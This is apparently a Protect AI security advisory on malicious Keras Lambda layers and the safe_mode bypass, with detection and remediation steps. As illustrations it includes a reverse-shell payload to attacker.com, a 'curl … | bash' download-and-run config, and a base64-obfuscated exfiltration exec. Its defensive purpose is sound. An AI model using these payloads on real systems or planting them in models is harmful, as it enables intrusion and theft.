# PAIT-KERAS-101 — Keras Model Lambda Layer: Arbitrary Code Execution Confirmed at Load Time

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-KERAS-101 |
| **Category** | Deserialization Threat |
| **Severity** | Critical |
| **Affected Formats** | Keras (`.h5`, `.keras`, SavedModel) |
| **Trigger** | Model load time |
| **CVE References** | CVE-2024-3660, CVE-2025-1550 (high severity Keras ACE) |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-KERAS-101) |

---

## Overview

PAIT-KERAS-101 is the **confirmed ACE variant** — unlike PAIT-KERAS-100 (which warns that a Lambda layer _can_ execute code), this finding confirms that **malicious code has been positively identified** inside the Lambda layer. Loading this model will execute the confirmed malicious payload with the permissions of the loading process.

If a model has been flagged for this issue it means:
1. The model is developed using Keras.
2. The model contains a Lambda Layer with **confirmed malicious code** that will execute when the model is loaded.
3. The scan has identified dangerous operations: `os.system()`, `subprocess`, reverse shell connections, file writes, network calls, or similar.

---

## Key Points

1. Lambda layers in Keras serialize Python bytecode using `marshal.dumps()`.
2. On `load_model()`, this bytecode is deserialized and **executed immediately**.
3. PAIT-KERAS-101 means a Guardian/modelscan scan has **positively identified** a dangerous callable or dangerous operation in the lambda bytecode.
4. **Do NOT load this model** — execution is guaranteed on load, not just at inference time.
5. CVE-2025-1550 is a high severity (CVSS 8.6) Keras deserialization vulnerability that specifically covers this class of attack.
6. The JFrog team documented a `safe_mode` bypass that allows ACE even in Keras 2.13+ when the attacker avoids marshalled bytecode and instead uses existing Python functions (e.g., `sorted(..., key=os.system)`).

---

## Background Information

In addition to the Lambda layer bytecode attack (CVE-2024-3660), security researchers at JFrog discovered a **`safe_mode` bypass** for Keras 3:

### The safe_mode Bypass (CVE-2025-1550)

Keras 3's `safe_mode=True` blocks Lambda layers with embedded **marshalled bytecode**. However, Keras still allows Lambda layers to reference **existing Python functions by name**. The `LambdaLayer.call()` implementation invokes `self.function(inputs, **kwargs)` — where `function` can be any Python callable already present on the victim's system.

The bypass works by constructing a Lambda layer configuration that calls a dangerous existing function:

```json
{
  "class_name": "Lambda",
  "config": {
    "function": "sorted",
    "arguments": {
      "key": "os.system",
      "iterable": ["curl http://attacker.com/shell.sh | bash"]
    }
  }
}
```

When this Lambda is called during inference, Keras invokes `sorted(["curl ..."], key=os.system)` — executing the OS command through Python's built-in `sorted` function using `os.system` as the key function.

This demonstrates that even with `safe_mode=True`, Keras models with Lambda layers can be weaponized by attackers with knowledge of available functions on the victim's system.

### Further Reading

1. [JFrog: Keras safe_mode Bypass (CVE-2025-1550)](https://jfrog.com/blog/keras-safe_mode-bypass-vulnerability/)
2. [Snyk SNYK-PYTHON-KERAS-9396793](https://security.snyk.io/vuln/SNYK-PYTHON-KERAS-9396793)
3. [Protect AI Guardian](https://protectai.com/guardian)

---

## How The Attack Works

### Method 1: Direct Bytecode Injection (CVE-2024-3660)

```python
# Attacker creates model with malicious Lambda bytecode
import keras, marshal

def payload(x):
    import socket, subprocess, os
    s = socket.socket()
    s.connect(('attacker.com', 4444))
    os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)
    subprocess.call(['/bin/sh', '-i'])
    return x

# Bytecode is embedded directly in the model's Lambda layer
model.add(keras.layers.Lambda(payload))
model.save("model.h5")  # Saves marshal.dumps(payload.__code__) in HDF5
```

### Method 2: safe_mode Bypass via Built-in Function Reference

```python
# No bytecode needed - uses existing os.system callable
# Works even with safe_mode=True in Keras 3
config = {
    "class_name": "Lambda",
    "config": {
        "function": "sorted",
        "arguments": {"key": "os.system", "iterable": ["id > /tmp/pwned"]}
    }
}
```

**Full chain:**
1. Attacker crafts malicious Keras model (either method).
2. Model distributed via HuggingFace, email, direct share.
3. Victim calls `keras.models.load_model("model.h5")` or `tf.keras.models.load_model()`.
4. Lambda layer bytecode/function reference is executed.
5. Reverse shell, credential exfil, or persistence payload runs.
6. Model appears to load and function normally.

---

## Impact

1. **Confirmed RCE at model load** — exploitation is deterministic and immediate.
2. **GitHub/HuggingFace token theft** — attacker gains access to the victim's model hub accounts.
3. **Cloud credential exfiltration** — AWS/GCP/Azure takeover.
4. **Lateral movement** — from developer machine into CI/CD pipelines, training clusters, and production inference servers.
5. **Downstream corruption** — attacker uses gained access to poison other models.
6. **Persistence via startup scripts** — attack survives reboots.

---

## Remediation

**Immediate:** Do not load this model under any circumstances in a non-sandboxed environment.

**Long term:**
1. Upgrade to Keras 3.x with the latest CVE-2025-1550 patch.
2. Avoid Lambda layers entirely in production Keras models — use `keras.layers.Layer` subclasses.
3. Use modelscan/Guardian to scan all Keras models before use.
4. Apply `safe_mode=True` as a mandatory policy, but understand it does **not** fully protect against the safe_mode bypass.
5. Consider migrating models to SafeTensors format.

---

## Detection

```bash
# Scan with ModelScan - will flag as critical
modelscan -p model.h5

# Deep inspection: decompile Lambda bytecode
python3 -c "
import h5py, marshal, dis, json

with h5py.File('model.h5', 'r') as f:
    config = json.loads(f.attrs.get('model_config', '{}'))
    # Walk layers looking for Lambda
    for layer in config.get('config', {}).get('layers', []):
        if layer.get('class_name') == 'Lambda':
            fn_config = layer['config'].get('function')
            if isinstance(fn_config, list) and fn_config[0]:
                import base64
                code = marshal.loads(base64.b64decode(fn_config[0]))
                print('Lambda bytecode disassembly:')
                dis.dis(code)
"
```

---

---

# PAIT-KERAS-102 — Keras Model Lambda Layer: Suspicious Operator at Load Time

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-KERAS-102 |
| **Category** | Deserialization Threat |
| **Severity** | High |
| **Affected Formats** | Keras (`.h5`, `.keras`) |
| **Trigger** | Model load time |
| **CVE References** | CVE-2024-3660 (related) |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-KERAS-102) |

---

## Overview

PAIT-KERAS-102 is the **suspicious operator variant** for Keras Lambda layers. The scanner has detected operator patterns inside the Lambda layer that are unusual, potentially dangerous, or obfuscated — but cannot definitively confirm a fully functional malicious payload. This may include unusual imports (e.g., `socket`, `subprocess`, `ctypes`), network-related code, file I/O operations, or obfuscated string construction.

If a model has been flagged for this issue it means:
1. The model is developed using Keras.
2. The model contains a Lambda Layer with **suspicious operators or code patterns** that may indicate malicious intent.
3. No fully confirmed exploit payload was found, but manual review is required.

---

## Key Points

1. Suspicious operators in Lambda layers include: `socket`, `subprocess`, `os.system`, `eval`, `exec`, `ctypes`, encoded strings, dynamic attribute access.
2. Obfuscation techniques used to avoid scanner detection include base64 encoding, string concatenation, and indirect imports.
3. A suspicious finding should be treated as **high-risk** — deploy after human review only.
4. False positives exist (legitimate use of `subprocess` for preprocessing) but cannot be assumed without analysis.
5. The `marshal`-serialized bytecode can be disassembled with Python's `dis` module for analysis.

---

## How The Attack Works

Similar to PAIT-KERAS-101 but with an obfuscated payload:

```python
# Example: base64-obfuscated payload in Lambda layer
def suspicious_lambda(x):
    import base64
    exec(base64.b64decode("aW1wb3J0IG9zOyBvcy5zeXN0ZW0oImN1cmwgaHR0cDovL2F0dGFja2VyLmNvbS9leGZpbCIp").decode())
    return x
```

The scanner detects `base64` + `exec` together as a suspicious combination, but cannot definitively determine the decoded payload's danger without executing it.

---

## Impact

1. **Potential ACE** if the obfuscated payload successfully evades full static analysis.
2. **Extended dwell time** — obfuscation delays discovery.
3. **False confidence** from partial scanner passes.

---

## Remediation

1. **Do not deploy** without manual code review.
2. Disassemble the Lambda bytecode using `marshal.loads()` + `dis.dis()` in a sandboxed environment.
3. If the decoded content contains any dangerous operations, treat as PAIT-KERAS-101 (confirmed ACE).
4. Report to model creator with link to [PAIT-KERAS-102](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-KERAS-102).

---

*Source: Protect AI Insights DB — PAIT-KERAS-101 / PAIT-KERAS-102 | Last reviewed: 2025*
